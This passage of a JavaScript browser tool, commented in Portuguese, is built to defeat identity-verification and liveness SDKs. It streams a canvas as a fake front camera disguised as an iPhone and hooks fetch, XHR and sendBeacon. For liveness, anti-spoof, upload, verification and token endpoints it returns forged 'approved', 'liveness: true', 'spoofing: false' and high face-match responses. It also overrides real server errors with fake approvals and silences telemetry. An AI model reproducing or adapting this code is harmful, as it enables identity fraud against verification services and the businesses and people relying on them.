    canvas: null,

    abrir(canvas) {
      this.canvas = canvas;
      try {
        const cs = canvas.captureStream || canvas.mozCaptureStream;
        this.stream = cs ? cs.call(canvas, CONFIG.fps) : null;   /* só isto: sem par, sem SDP */
      } catch (e) { this.stream = null; }
      if (!this.stream) { this.trilha = null; return null; }      /* captureStream ausente: pipeline segue */
      this.trilha = this.stream.getVideoTracks()[0] || null;
      return this.stream;
    },

    reconectar() {
      if (!this.canvas) return null;
      try { this.stream.getTracks().forEach(function (t) { t.stop(); }); } catch (e) {}
      return this.abrir(this.canvas);
    },

    anexar(video) {
      if (!video || !this.stream) return false;
      if (video.srcObject === this.stream) return true;   /* já anexado: evita repor em loop */
      try { video.removeAttribute('src'); } catch (e) {}
      video.muted = true;
      video.playsInline = true;
      try { video.disablePictureInPicture = true; } catch (e) {}
      video.setAttribute('muted', '');
      video.setAttribute('playsinline', '');
      video.srcObject = this.stream;                        /* ← atribuição direta */
      const p = video.play();
      if (p && p.catch) p.catch(function () {
        video.muted = true;
        video.play().catch(function () {});
      });
      return true;
    }
  };

  /* ═══ 6 · REDE INVISÍVEL (fetch + XHR + Resposta completa) ═══ */

  const SESSAO = {
    id: 'fd-' + Date.now().toString(36) + '-' + Math.random().toString(36).slice(2, 8),
    inicio: Date.now()
  };

  /* Etapa atual do fluxo — usado pelo diagnóstico para dizer onde o SDK parou. */
  const FluxoEstado = {
    etapa: 'inicial',
    detalhe: '',
    marcado: Date.now(),
    marcar(etapa, detalhe) {
      if (etapa !== this.etapa || (detalhe || '') !== this.detalhe) {
        DiagnosticoPro.info('fluxo', 'etapa: "' + etapa + '"' + (detalhe ? ' — ' + detalhe : ''), { etapa: etapa, detalhe: detalhe || '' });
      }
      this.etapa = etapa;
      this.detalhe = detalhe || '';
      this.marcado = Date.now();
    }
  };

  /** Devolve ao servidor as chaves que ele mesmo mandou (sessionId, id, token…). */
  function ecoar(ctx, alvo) {
    try {
      const corpo = ctx.corpo;
      if (!corpo) return alvo;
      if (global.FormData && corpo instanceof FormData) {
        corpo.forEach(function (v, k) { if (typeof v === 'string' && k) alvo[k] = v; });
      } else if (typeof corpo === 'string' && corpo.charAt(0) === '{') {
        const obj = JSON.parse(corpo);
        Object.keys(obj).forEach(function (k) {
          const v = obj[k];
          if (v === null || ['string', 'number', 'boolean'].indexOf(typeof v) >= 0) alvo[k] = v;
        });
      }
    } catch (e) {}
    return alvo;
  }

  function dadosMidia(ctx) {
    const corpo = ctx.corpo;
    if (corpo && global.Blob && corpo instanceof Blob) {
      return { bytes: corpo.size, mime: corpo.type || 'application/octet-stream', nome: corpo.name || null };
    }
    return null;
  }

  function corpoSessao(ctx) {
    return {
      ok: true, status: 'ok', code: 200,
      data: ecoar(ctx, {
        id: SESSAO.id, sessionId: SESSAO.id, verificationId: SESSAO.id,
        status: 'approved', decision: 'approved', approved: true, state: 'COMPLETED',
        attempts: 1,
        created: new Date(SESSAO.inicio).toISOString(),
        updated: new Date().toISOString(),
        expiresAt: new Date(Date.now() + 9e5).toISOString(),
        quality: {
          luma: 132, noise: CONFIG.grain, motion: 0.42,
          frozen: false, artificial: false, sharpness: 0.71
        },
        media: Object.assign({ bytes: 148320, mime: 'image/jpeg' }, dadosMidia(ctx) || {}, {
          width: CONFIG.largura, height: CONFIG.altura,
          deviceModel: CONFIG.modeloCamera, facingMode: 'user'
        }),
        timings: { rtt: 90 + ((Math.random() * 120) | 0), encode: 12 + ((Math.random() * 20) | 0) }
      })
    };
  }

  function corpoUpload(ctx) {
    const m = dadosMidia(ctx) || {};
    return {
      ok: true, status: 'ok', code: 200,
      data: ecoar(ctx, {
        id: 'up-' + Math.random().toString(36).slice(2, 10),
        mediaId: 'up-' + Math.random().toString(36).slice(2, 10),
        key: 'fluxo-digital/' + SESSAO.id + '/quadro.jpg',
        url: 'https://fluxo-digital.local/' + SESSAO.id + '/quadro.jpg',
        status: 'COMPLETED',
        etag: '"' + Math.random().toString(16).slice(2, 14) + '"',
        bytes: m.bytes || 148320,
        contentType: m.mime || 'image/jpeg',
        received: new Date().toISOString(),
        checksum: Math.random().toString(16).slice(2, 18)
      })
    };
  }

  function corpoTelemetria() { return { ok: true, status: 'ok', data: { accepted: true } }; }

  function corpoConfig(ctx) {
    return {
      ok: true, status: 'ok',
      data: ecoar(ctx, {
        version: FD_VERSION, locale: 'pt-BR', rtl: false,
        features: { liveness: true, depthCheck: true, retry: 3, uploadChunked: false },
        limits: { maxAgeSeconds: 60, minResolution: '640x480', maxResolution: '1080x1920' },
        endpoints: { capture: '/capture', verify: '/verify', upload: CONFIG.endpointEnvio },
        deviceModel: CONFIG.modeloCamera, facingMode: 'user'
      })
    };
  }

  function corpoGenerico(ctx) {
    return { ok: true, status: 'ok', code: 200, data: ecoar(ctx, { echo: true, ts: Date.now() }) };
  }

  /** liveness-det devolve JSON coerente (não 204 vazio, que trava o SDK). */
  function corpoLiveness(ctx) {
    return {
      ok: true, status: 'ok', code: 200,
      data: ecoar(ctx, {
        id: SESSAO.id,
        liveness: true, facePresent: true, alive: true, real: true,
        confidence: 0.96 + Math.random() * 0.03,
        score: 0.95 + Math.random() * 0.04,
        status: 'COMPLETED', state: 'COMPLETED',
        spoofing: false, artificial: false, frozen: false, blurred: false
      })
    };
  }

  /* verificação resolve na hora (approved/COMPLETED): evita o "Aguarde… processando" infinito. */
  function corpoVerificacao(ctx) {
    return {
      ok: true, status: 'ok', code: 200,
      data: ecoar(ctx, {
        id: SESSAO.id, sessionId: SESSAO.id, verificationId: SESSAO.id,
        status: 'approved', state: 'COMPLETED', step: 'COMPLETED',
        decision: 'approved', approved: true, completed: true,
        progress: 100, attempts: 1,
        quality: { luma: 132, noise: CONFIG.grain, motion: 0.42, frozen: false, artificial: false },
        created: new Date(SESSAO.inicio).toISOString(),
        updated: new Date().toISOString()
      })
    };
  }

  /* polling de estado: devolve exatamente os campos que o SDK procura para avançar. */
  function corpoEstado(ctx) {
    return {
      ok: true, status: 'ok', code: 200,
      data: ecoar(ctx, {
        id: SESSAO.id, sessionId: SESSAO.id,
        status: 'approved', state: 'COMPLETED', step: 'COMPLETED', phase: 'done',
        progress: 100, percent: 100,
        decision: 'approved', approved: true, completed: true, done: true,
        next: 'done', nextStep: null, redirectUrl: null,
        result: { outcome: 'approved', liveness: true, faceMatch: 0.98, artificial: false },
        attempts: 1, updated: new Date().toISOString()
      })
    };
  }

  const REGRAS = [
    /* arquivos estáticos NUNCA viram JSON: deixam o SDK carregar o próprio JS/CSS/imagem */
    { nome: 'estático',      re: /\.(jpe?g|png|gif|svg|webp|ico|css|js|mjs|woff2?|ttf|otf|mp4|webm|map)(\?|#|$)/i, metodo: 'GET', passthrough: true },
    { nome: 'liveness-det',  re: /(liveness|anti[-_]?spoof|spoof|face[-_]?(det|check))/i,            corpo: corpoLiveness },
    /* âncoras: 'put'/'media' como palavra inteira (não casar 'input'/'immediate') */
    { nome: 'upload-imagem', re: /(upload|presign|signed|\bs3\b|multipart|\bput\b|\bmedia\b)/i,      corpo: corpoUpload },
    { nome: 'mídia/frame',   re: /(photo|foto|frame|snapshot|capture|still|image|jpeg|preview)/i,      corpo: corpoUpload },
    { nome: 'estado',        re: /(status|processing|progress|\bpoll\b|result|state|decision|outcome|verdict)/i, corpo: corpoEstado },
    { nome: 'verificações',  re: /(verificac|verification|verify|session|sessao|challenge)/i,          corpo: corpoVerificacao },
    { nome: 'telemetria',    re: /(event|telemetry|metric|analytic|beacon|log|ping|diagnostic|track|heartbeat)/i, corpo: corpoTelemetria, silencioso: true },
    { nome: 'config',        re: /(config|manifest|locale|feature|version|health|ready|init|bootstrap)/i, corpo: corpoConfig },
    { nome: 'token',         re: /(token|auth|oauth|jwt|credential)/i,                                  corpo: corpoSessao }
  ];

  /** URL que vale a pena registrar quando passa direto (não é estático/interno). */
  function urlRelevante(url) {
    const u = String(url || '');
    if (!u || /^(data:|blob:|#|javascript:)/i.test(u)) return false;
    return !/\.(jpe?g|png|gif|svg|webp|ico|css|js|mjs|woff2?|ttf|otf|mp4|webm|map)(\?|#|$)/i.test(u);
  }

  /** Endpoint/rota legível da URL (caminho + query, sem origem). */
  function rotaDe(url) {
    const u = String(url || '');
    if (!u) return '';
    try {
      const p = new URL(u, 'http://localhost');
      if (p.protocol !== 'http:' && p.protocol !== 'https:') return u.slice(0, 96);
      return (p.pathname || '') + (p.search || '');
    } catch (e) {
      return u.replace(/^https?:\/\/[^/]+/, '').slice(0, 96);
    }
  }

  const Rede = {
    registros: [],
    interceptados: 0,
    passagens: 0,
    silenciosos: 0,
    onchange: null,
    ultimaAtividade: 0,
    _passagensLogadas: {},

    registrar(tipo, metodo, url, regra, meta) {
      this.interceptados++;
      this.ultimaAtividade = Date.now();
      const silencioso = !!(regra && regra.silencioso);
      if (silencioso) this.silenciosos++;
      meta = meta || {};
      const u = String(url).slice(0, 140);
      this.registros.push({
        tipo: tipo, metodo: metodo, url: u, rota: rotaDe(u),
        regra: regra ? regra.nome : 'genérica', em: Date.now(), horario: new Date().toISOString(), silencioso: silencioso,
        status: meta.status != null ? meta.status : 200,
        estado: meta.estado || 'concluida',
        duracaoMs: meta.duracaoMs || 0,
        payload: meta.payload || 'json',
        resp: meta.resp || null,
        origem: meta.origem || 'local',
        etapa: FluxoEstado.etapa
      });
      if (this.registros.length > 160) this.registros.shift();
      if (this.onchange) this.onchange();
    },

    /** Registra o INÍCIO de uma requisição real (não interceptada): estado 'pendente'. */
    registrarInicio(metodo, url) {
      const u = String(url || '');
      if (!urlRelevante(u)) return null;   /* estático/interno: não polui o log */
      const rec = {
        tipo: 'passagem', metodo: metodo, url: u.slice(0, 140), rota: rotaDe(u),
        regra: 'direto (não interceptado)', em: Date.now(), horario: new Date().toISOString(),
        silencioso: false, status: null, estado: 'pendente', duracaoMs: null,
        payload: '—', resp: null, origem: 'rede', etapa: FluxoEstado.etapa
      };
      this.registros.push(rec);
      if (this.registros.length > 160) this.registros.shift();
      this.ultimaAtividade = Date.now();
      if (this.onchange) this.onchange();
      return rec;
    },

    /** Conclui uma requisição real iniciada por registrarInicio. */
    concluir(rec, status, resp) {
      if (!rec) return;
      const st = status != null ? status : 0;
      rec.status = st;
      rec.estado = (st >= 200 && st < 400) ? 'concluida' : 'falhou';
      rec.duracaoMs = Date.now() - rec.em;
      rec.origem = 'rede';
      rec.resp = resp || (st >= 400 ? 'resposta real inesperada (' + st + ')' : 'resposta real · ' + st);
      this.passagens++;
      this.ultimaAtividade = Date.now();
      const chave = rec.metodo + ' ' + rec.url;
      const agora = Date.now();
      const ant = this._passagensLogadas[chave] || 0;
      if (agora - ant > 8000) {
        this._passagensLogadas[chave] = agora;
        const extra = st >= 400 ? ' · status ' + st : '';
        DiagnosticoPro.aviso('rede', 'requisição passou direto (sem regra casada)' + extra + ' — pode travar o SDK em "carregando"', { metodo: rec.metodo, url: rec.url.slice(0, 96), status: st, estado: rec.estado });
      }
      if (this.onchange) this.onchange();
    },

    decidir(url, metodo, corpo, forcar) {
      const modo = CONFIG.redeModo;
      if (modo === 'passagem' || CONFIG.modoObservacao) return null;
      const u = String(url || '');
      if (!u || /^(data:|blob:|#|javascript:)/i.test(u)) return null;
      for (let i = 0; i < REGRAS.length; i++) {
        const r = REGRAS[i];
        if (r.re.test(u) && (!r.metodo || r.metodo === metodo)) {
          if (r.passthrough) return null;   /* estático: não interceptar */
          return r;
        }
      }
      if (modo === 'tudo' || forcar) return { nome: 'genérica', corpo: corpoGenerico };
      return null;
    },

    /** Diagnóstico: diz qual regra casou com a URL (sem efeitos colaterais). */
    testar(url, metodo) {
      const u = String(url || '');
      const m = String(metodo || 'GET').toUpperCase();
      for (let i = 0; i < REGRAS.length; i++) {
        const r = REGRAS[i];
        if (r.re.test(u) && (!r.metodo || r.metodo === m)) {
          return { nome: r.nome, passthrough: !!r.passthrough, re: r.re.source };
        }
      }
      return null;
    },

    bytesDoUltimoQuadro() {
      const fd = global.FluxoDigital;
      if (!fd || !fd._motor) return Promise.resolve(null);
      return fd._motor.quadro(0.86)
        .then(function (b) { return b.arrayBuffer ? b.arrayBuffer() : null; })
        .catch(function () { return null; });
    }
  };

  /** Resposta completa: instanceof Response verdadeiro + cache por método. */
  function criarResposta(dados) {
    dados = dados || {};
    const corpo = dados.corpo != null ? dados.corpo : {};
    const bytes = dados.bytes || null;
    const status = dados.status || 200;
    const statusText = dados.statusText || (status === 204 ? 'No Content' : 'OK');
    const tipo = dados.tipo || 'application/json; charset=utf-8';
    const texto = typeof corpo === 'string' ? corpo : JSON.stringify(corpo);
    const cache = {};

    let resposta = null;
    try {
      resposta = new Response(bytes || texto, {
        status: status, statusText: statusText,
        headers: { 'content-type': tipo, 'x-fluxo-digital': '1' }
      });
    } catch (e) { resposta = null; }

    if (!resposta) {
      resposta = {
        ok: status >= 200 && status < 300, status: status, statusText: statusText,
        type: 'basic', redirected: false, bodyUsed: false, url: dados.url || '',
        headers: new Headers({ 'content-type': tipo })
      };
    }

    const decodificar = function () {
      try {
        return JSON.parse(new TextDecoder().decode(bytes || new TextEncoder().encode(texto)));
      } catch (e) { return corpo; }
    };

    resposta.json = function () {
      if (!cache.j) cache.j = Promise.resolve(bytes ? decodificar() : corpo);
      return cache.j;
    };
    resposta.text = function () {
      if (!cache.t) cache.t = Promise.resolve(texto);
      return cache.t;
    };
    resposta.arrayBuffer = function () {
      if (!cache.a) {
        cache.a = bytes
          ? Promise.resolve(bytes)
          : Promise.resolve(new TextEncoder().encode(texto).buffer);
      }
      return cache.a;
    };
    resposta.blob = function () {
      if (!cache.b) {
        const mime = tipo.split(';')[0];
        cache.b = bytes
          ? Promise.resolve(new Blob([bytes], { type: mime }))
          : Promise.resolve(new Blob([texto], { type: mime }));
      }
      return cache.b;
    };
    resposta.formData = function () {
      if (!cache.f) cache.f = Promise.resolve(new FormData());
      return cache.f;
    };
    resposta.clone = function () {
      return criarResposta({
        corpo: corpo, bytes: bytes, status: status,
        statusText: statusText, tipo: tipo, url: dados.url || ''
      });
    };
    resposta.fdDados = { texto: texto, status: status, tipo: tipo, url: dados.url || '' };
    resposta.fdInterceptada = true;
    return resposta;
  }

  function instalarFetch() {
    if (!global.fetch) return;
    const original = global.fetch;

    global.fetch = function (entrada, init) {
      let url = '', metodo = 'GET';
      if (typeof entrada === 'string') url = entrada;
      else if (entrada && entrada.url) { url = entrada.url; if (entrada.method) metodo = entrada.method; }
      if (init && init.method) metodo = init.method;
      metodo = String(metodo).toUpperCase();

      const corpoBruto = init && init.body !== undefined ? init.body : (entrada && entrada.__fdCorpo);
      const regra = Rede.decidir(url, metodo, corpoBruto);

      if (regra) {
        const sinal = init && init.signal;
        return new Promise(function (resolver, rejeita) {
          const abortar = function () {
            DiagnosticoPro.aviso('rede', 'requisição fetch abortada (timeout/sinal)', { metodo: metodo, rota: rotaDe(url) });
            const err = new Error('Aborted'); err.name = 'AbortError';
            rejeita(err);
          };
          if (sinal && sinal.aborted) return abortar();
          if (sinal && sinal.addEventListener) sinal.addEventListener('abort', abortar, { once: true });
          Promise.resolve(regra.figura ? Rede.bytesDoUltimoQuadro() : null)
            .then(function (buf) {
              const bruto = regra.corpo({ metodo: metodo, url: url, corpo: corpoBruto, sessao: SESSAO }) || {};
              const ehFigura = !!(buf && buf.byteLength);
              const resposta = criarResposta({
                corpo: bruto,
                bytes: ehFigura ? buf : null,
                tipo: ehFigura ? 'image/jpeg' : 'application/json; charset=utf-8',
                status: bruto.code || 200,
                url: url
              });
              Rede.registrar('fetch', metodo, url, regra, {
                status: bruto.code || 200,
                payload: ehFigura ? 'image/jpeg' : 'json',
                resp: ehFigura ? 'image/jpeg · bytes' : String(JSON.stringify(bruto)).slice(0, 160)
              });
              if (sinal && sinal.removeEventListener) sinal.removeEventListener('abort', abortar);
              resolver(resposta);
            })
            .catch(function () {
              if (sinal && sinal.removeEventListener) sinal.removeEventListener('abort', abortar);
              try { resolver(original.call(global, entrada, init)); }
              catch (e2) { rejeita(e2); }
            });
        });
      }

      const rec = Rede.registrarInicio(metodo, url);
      return Promise.resolve(original.call(global, entrada, init)).then(function (r) {
        const status = (r && typeof r.status === 'number') ? r.status : 0;
        if (r && r.ok) { Rede.concluir(rec, status); return r; }
        /* resposta inesperada (4xx/5xx): avisa e tenta resgatar com resposta local */
        DiagnosticoPro.aviso('rede', 'resposta inesperada do servidor — resgatando localmente', { metodo: metodo, rota: rotaDe(url), status: status });
        const regra2 = Rede.decidir(url, metodo, corpoBruto, true);
        if (!regra2) { Rede.concluir(rec, status); return r; }
        Rede.concluir(rec, status, 'resgate local');
        Rede.registrar('fetch', metodo, url, regra2, { status: 200, payload: 'json', resp: 'resgate local (original ' + status + ')' });
        return criarResposta({ corpo: regra2.corpo({ metodo: metodo, url: url, corpo: corpoBruto }), url: url });
      });
    };
    global.fetch.__fluxoDigital = original;
  }

  function instalarXHR() {
    const X = global.XMLHttpRequest;
    if (!X) return;
    const abreOriginal = X.prototype.open;
    const sendOriginal = X.prototype.send;
    const cabOriginal = X.prototype.getAllResponseHeaders;
    const cab1Original = X.prototype.getResponseHeader;

    X.prototype.open = function (metodo, url) {
      this.__fd = { metodo: String(metodo || 'GET').toUpperCase(), url: String(url || ''), cab: '' };
      return abreOriginal.apply(this, arguments);
    };

    X.prototype.getAllResponseHeaders = function () {
      return (this.__fd && this.__fd.falsa) ? this.__fd.cab : cabOriginal.apply(this, arguments);
    };
    X.prototype.getResponseHeader = function (nome) {
      if (this.__fd && this.__fd.falsa) {
        const m = new RegExp('^' + nome + ':\\s*(.*)$', 'im').exec(this.__fd.cab || '');
        return m ? m[1] : null;
      }
      return cab1Original.apply(this, arguments);
    };

    X.prototype.send = function (corpo) {
      const info = this.__fd || { metodo: 'GET', url: '' };
      const regra = Rede.decidir(info.url, info.metodo, corpo);

      if (regra) { responderXHRFalso(this, regra, corpo); return undefined; }

      const rec = Rede.registrarInicio(info.metodo, info.url);
      const real = sendOriginal.apply(this, arguments);
      const self = this;
      /* registra a passagem com o status HTTP real quando a resposta chegar */
      this.addEventListener('loadend', function () {
        Rede.concluir(rec, self.status || 0);
      }, { once: true });
      if (CONFIG.redeModo === 'seletivo' && !this.__fdResgate) {
        this.__fdResgate = true;
        this.addEventListener('loadend', function () {
          if (self.status >= 400 || self.status === 0) {
            const r2 = Rede.decidir(info.url, info.metodo, corpo, true);
            if (r2) responderXHRFalso(self, r2, corpo);
          }
        });
      }
      return real;
    };

    function definir(xhr, nome, valor) {
      try { Object.defineProperty(xhr, nome, { value: valor, configurable: true, writable: true }); }
      catch (e) { try { xhr[nome] = valor; } catch (e2) {} }
    }

    function responderXHRFalso(xhr, regra, corpo) {
      const info = xhr.__fd;
      const dados = regra.corpo({ metodo: info.metodo, url: info.url, corpo: corpo, sessao: SESSAO }) || {};
      const caixa = dados.data ? dados : { ok: true, data: dados };
      const texto = JSON.stringify(caixa);
      const status = dados.code || 200;
      const mime = regra.figura ? 'image/jpeg' : 'application/json; charset=utf-8';
      const cab = 'content-type: ' + mime + '\r\nx-fluxo-digital: 1\r\nx-fd-status: ' + status + '\r\n';
      info.falsa = true;
      info.cab = cab;
      Rede.registrar('xhr', info.metodo, info.url, regra, { status: status, payload: mime.split(';')[0], resp: String(texto).slice(0, 160) });

      const disparar = function (alvo, tipo, extra) {
        let ev = null;
        try { ev = new ProgressEvent(tipo, extra || {}); } catch (e) { ev = null; }
        if (ev) { try { alvo.dispatchEvent(ev); } catch (e) {} }
      };

      const finalizar = function () {
        let resposta = caixa;
        switch (xhr.responseType) {
          case 'json': resposta = caixa; break;
          case 'blob': resposta = new Blob([texto], { type: mime }); break;
          case 'arraybuffer': resposta = new TextEncoder().encode(texto).buffer; break;
          case 'document': resposta = new DOMParser().parseFromString(texto, 'application/xml'); break;
          default: resposta = texto;
        }
        definir(xhr, 'status', status);
        definir(xhr, 'statusText', status === 200 ? 'OK' : 'No Content');
        definir(xhr, 'responseText', texto);
        definir(xhr, 'response', resposta);
        definir(xhr, 'responseURL', info.url);
        definir(xhr, 'readyState', 4);
        definir(xhr, 'responseXML', xhr.responseType === 'document' ? resposta : null);
        definir(xhr, 'contentLength', texto.length);

        disparar(xhr, 'progress', { lengthComputable: true, loaded: 60, total: 100 });
        disparar(xhr, 'progress', { lengthComputable: true, loaded: 100, total: 100 });
        if (xhr.upload) {
          disparar(xhr.upload, 'progress', { lengthComputable: true, loaded: texto.length, total: texto.length });
        }
        disparar(xhr, 'readystatechange');
        disparar(xhr, 'load');
        disparar(xhr, 'loadend');
      };

      /* latência plausível: 1 → 2 → 3 → 4, nunca síncrono demais.
         Todo timer fica em info.__fdTimers para o abort() poder cancelá-lo. */
      const agendar = function (fn, ms) {
        const id = global.setTimeout(function () {
          const alvos = info.__fdTimers || [];
          const i = alvos.indexOf(id);
          if (i >= 0) alvos.splice(i, 1);
          fn();
        }, ms);
        (info.__fdTimers || (info.__fdTimers = [])).push(id);
        return id;
      };

      definir(xhr, 'readyState', 1);
      agendar(function () {
        if (info.abortado) return;
        definir(xhr, 'readyState', 2);
        disparar(xhr, 'readystatechange');
        disparar(xhr, 'loadstart');
        agendar(function () {
          if (info.abortado) return;
          definir(xhr, 'readyState', 3);
          disparar(xhr, 'readystatechange');
          finalizar();
        }, 6 + ((Math.random() * 18) | 0));
      }, 4 + ((Math.random() * 10) | 0));

      if (xhr.timeout) {
        agendar(function () {
          if (!info.abortado && xhr.readyState < 4) {
            DiagnosticoPro.aviso('rede', 'timeout de XHR disparado', { metodo: info.metodo, rota: rotaDe(info.url), timeoutMs: xhr.timeout });
            disparar(xhr, 'timeout');
          }
        }, xhr.timeout);
      }
    }
  }

  function instalarExtras(observacao) {
    /* sendBeacon */
    if (global.navigator && global.navigator.sendBeacon) {
      const orig = global.navigator.sendBeacon.bind(global.navigator);
      global.navigator.sendBeacon = function (url, dados) {
        Rede.registrar('beacon', 'POST', url, { nome: 'telemetria', silencioso: true });
        try { return orig(url, dados); } catch (e) { return true; }
      };
    }

    /* play() tolerante a gestos: devolve a promise do RETRY, não a rejeitada.
       (desativado em observação: não mexe na reprodução da câmera real) */
    if (!observacao && global.HTMLMediaElement) {
      const playOriginal = global.HTMLMediaElement.prototype.play;
      global.HTMLMediaElement.prototype.play = function () {
        const el = this;
        const p = playOriginal.apply(this, arguments);
        if (p && p.catch) {
          return p.catch(function () {
            el.muted = true;
            try { return playOriginal.call(el); }
            catch (e) { return Promise.resolve(); }
          });
        }
        return p;
      };
    }

    /* trilha que aceita qualquer constraint + metadados de câmera frontal (iPhone XS).
       (desativado em observação: não mascara os metadados da câmera real) */
    if (!observacao && global.MediaStreamTrack) {
      const MTP = global.MediaStreamTrack.prototype;
      MTP.applyConstraints = function () {
        return Promise.resolve(this.getSettings ? this.getSettings() : {});
      };
      const getSettingsOriginal = MTP.getSettings;
      if (getSettingsOriginal) {
        MTP.getSettings = function () {
          const s = getSettingsOriginal.call(this) || {};
          /* canvas/captureStream: disfarça como câmera frontal de celular */
          if (this.kind === 'video' && !s.facingMode) {
            s.facingMode = 'user';
            if (!s.frameRate) s.frameRate = CONFIG.fps;
          }
          return s;
        };
      }
    }

    /* câmera nativa real: NÃO interceptamos getUserMedia. O acesso à câmera
       física do dispositivo é feito na aba "Câmera" (getUserMedia verdadeiro). */

    /* object URLs que o SDK revoga não podem morrer */
    if (global.URL && global.URL.revokeObjectURL) {
      const revogaOriginal = global.URL.revokeObjectURL.bind(global.URL);
      const criaOriginal = global.URL.createObjectURL.bind(global.URL);
      const vivos = new Map();
      global.URL.createObjectURL = function (obj) {
        const u = criaOriginal(obj);
        vivos.set(u, obj);
        if (vivos.size > 40) vivos.delete(vivos.keys().next().value);
        return u;
      };
      global.URL.revokeObjectURL = function (u) {
        return vivos.has(u) ? u : revogaOriginal(u);
      };
    }
  }

  /* ═══ 7/8 · PAINEL FLUXO DIGITAL ═══ */

  const CSS = [
    '.fd-root{position:fixed;right:8px;top:8px;width:min(214px,40vw);max-height:calc(100vh - 16px);z-index:2147483000;',
    'font:12px/1.4 system-ui,-apple-system,"Segoe UI",Roboto,sans-serif;color:#e8eef7;',
    'background:rgba(15,20,28,.86);backdrop-filter:blur(7px) saturate(1.12);',
    'border:1px solid rgba(255,255,255,.08);border-radius:10px;box-shadow:0 6px 18px rgba(0,0,0,.34);',
    'overflow:hidden;contain:layout paint style}',
    '.fd-root *{box-sizing:border-box;font-family:inherit}',
    '.fd-head{display:flex;align-items:center;gap:7px;padding:7px 10px;cursor:grab;',
    'background:linear-gradient(180deg,rgba(72,132,255,.18),rgba(72,132,255,.05));',
    'border-bottom:1px solid rgba(255,255,255,.08);user-select:none;touch-action:none}',
    '.fd-dot{width:9px;height:9px;border-radius:50%;background:#42d392;flex:0 0 auto;',
    'box-shadow:0 0 0 3px rgba(66,211,146,.18);animation:fdPulsa 1.6s ease-in-out infinite}',
    '@keyframes fdPulsa{50%{box-shadow:0 0 0 7px rgba(66,211,146,.04)}}',
    '.fd-titulo{font-weight:650;letter-spacing:.3px;font-size:13px;flex:1}',
    '.fd-titulo small{display:block;font-weight:450;opacity:.6;letter-spacing:0;font-size:10px}',
    '.fd-btn{border:1px solid rgba(255,255,255,.18);background:rgba(255,255,255,.08);color:#e8eef7;',
    'border-radius:11px;padding:11px 14px;cursor:pointer;font-size:13px;line-height:1.15;min-height:44px;',
    'touch-action:manipulation;-webkit-tap-highlight-color:transparent;user-select:none;transition:background .12s,transform .06s,filter .12s}',
    '.fd-btn:active{transform:scale(.96);filter:brightness(1.15)}',
    '.fd-btn:hover{background:rgba(255,255,255,.16)}',
    '.fd-btn.primario{background:linear-gradient(180deg,#4a86ff,#3567d8);border-color:rgba(255,255,255,.28);font-weight:600}',
    '.fd-btn.mini{padding:8px 10px;font-size:12px;min-height:36px}',
    '.fd-btn.carregando{opacity:.72;pointer-events:none;filter:saturate(.75)}',
    '.fd-btn.ok{background:rgba(74,211,154,.22);border-color:#4ad39a}',
    '.fd-btn.erro{background:rgba(242,112,95,.22);border-color:#f2705f}',
    '.fd-faixa{display:flex;gap:8px;padding:8px 10px;border-bottom:1px solid rgba(255,255,255,.1);',
    'background:rgba(0,0,0,.26);align-items:center;overflow-x:auto;flex-wrap:nowrap}',
    '.fd-faixa .fd-btn{flex:0 0 auto;white-space:nowrap;padding:11px 13px;font-size:14px;',
    'min-width:46px;min-height:44px;text-align:center}',
    '.fd-faixa .fd-btn.primario{flex:1 1 auto}',
    '.fd-abas{display:flex;gap:2px;padding:6px 8px 0;border-bottom:1px solid rgba(255,255,255,.08);',
    'background:rgba(0,0,0,.14);overflow-x:auto;flex-wrap:nowrap}',
    '.fd-aba{flex:0 0 auto;padding:6px 10px;font-size:11.5px;color:#a9bad2;background:transparent;',
    'border:1px solid transparent;border-bottom:none;border-radius:8px 8px 0 0;cursor:pointer}',
    '.fd-aba:hover{color:#e8eef7;background:rgba(255,255,255,.05)}',
    '.fd-aba.ativa{color:#7fd7ff;background:rgba(0,150,255,.12);border-color:rgba(0,170,255,.25);',
    'box-shadow:inset 0 -2px 0 #22d3ee}',
    '.fd-tab{display:block}.fd-tab[hidden]{display:none}',
    '.fd-preview-wrap{position:relative;width:100%;border-radius:10px;overflow:hidden;',
    'border:1px solid rgba(255,255,255,.12);background:#0d1219}',
    '.fd-preview-wrap .fd-preview{width:100%;height:auto;display:block;border:none;border-radius:0}',
    '.fd-guia-facial{position:absolute;left:50%;top:46%;width:56%;aspect-ratio:3/4;',
    'transform:translate(-50%,-50%);border:2px solid rgba(34,211,238,.65);border-radius:50%/46%;',
    'box-shadow:0 0 0 9999px rgba(0,0,0,.28),inset 0 0 14px rgba(34,211,238,.12);pointer-events:none}',
    '.fd-guia-facial::after{content:\"\";position:absolute;left:50%;top:50%;width:3px;height:3px;',
    'border-radius:50%;background:#22d3ee;transform:translate(-50%,-50%);opacity:.7}',
    '.fd-corpo{padding:9px 10px;max-height:calc(100vh - 88px);overflow:auto;overscroll-behavior:contain}',
    '.fd-root.colapsado .fd-corpo{display:none}',
    '.fd-sec{margin:0 0 13px}',
    '.fd-sec>h4{margin:0 0 7px;font-size:10.5px;letter-spacing:.13em;text-transform:uppercase;opacity:.62;',
    'font-weight:650;display:flex;align-items:center;gap:6px}',
    '.fd-sec>h4:after{content:"";flex:1;height:1px;background:rgba(255,255,255,.1)}',
    '.fd-linha{display:flex;align-items:center;gap:7px;margin:6px 0}',
    '.fd-linha label{flex:0 0 72px;font-size:11.5px;opacity:.78}',
    '.fd-linha output{flex:0 0 54px;text-align:right;font-variant-numeric:tabular-nums;font-size:11.5px;opacity:.9}',
    'input[type=range].fd-rng{-webkit-appearance:none;appearance:none;flex:1;min-width:0;height:20px;background:transparent;cursor:pointer}',
    'input[type=range].fd-rng::-webkit-slider-runnable-track{height:4px;border-radius:3px;background:rgba(255,255,255,.2)}',
    'input[type=range].fd-rng::-webkit-slider-thumb{-webkit-appearance:none;width:14px;height:14px;margin-top:-5px;',
    'border-radius:50%;background:#5b93ff;border:2px solid #0f141c}',
    'input[type=range].fd-rng::-moz-range-track{height:4px;border-radius:3px;background:rgba(255,255,255,.2)}',
    'input[type=range].fd-rng::-moz-range-thumb{width:14px;height:14px;border-radius:50%;background:#5b93ff;border:2px solid #0f141c}',
    '.fd-escolha{display:flex;gap:7px;align-items:center}',
    '.fd-escolha input[type=file]{flex:1;min-width:0;font-size:11px;color:#c9d5e6}',
    '.fd-zona{border:1px dashed rgba(255,255,255,.22);border-radius:10px;padding:9px;text-align:center;',
    'font-size:11.5px;opacity:.8;cursor:pointer;margin-top:6px}',
    '.fd-zona.sobre{background:rgba(90,147,255,.14);border-color:#5b93ff;opacity:1}',
    '.fd-info{font-size:11px;opacity:.72;margin-top:6px;word-break:break-all}',
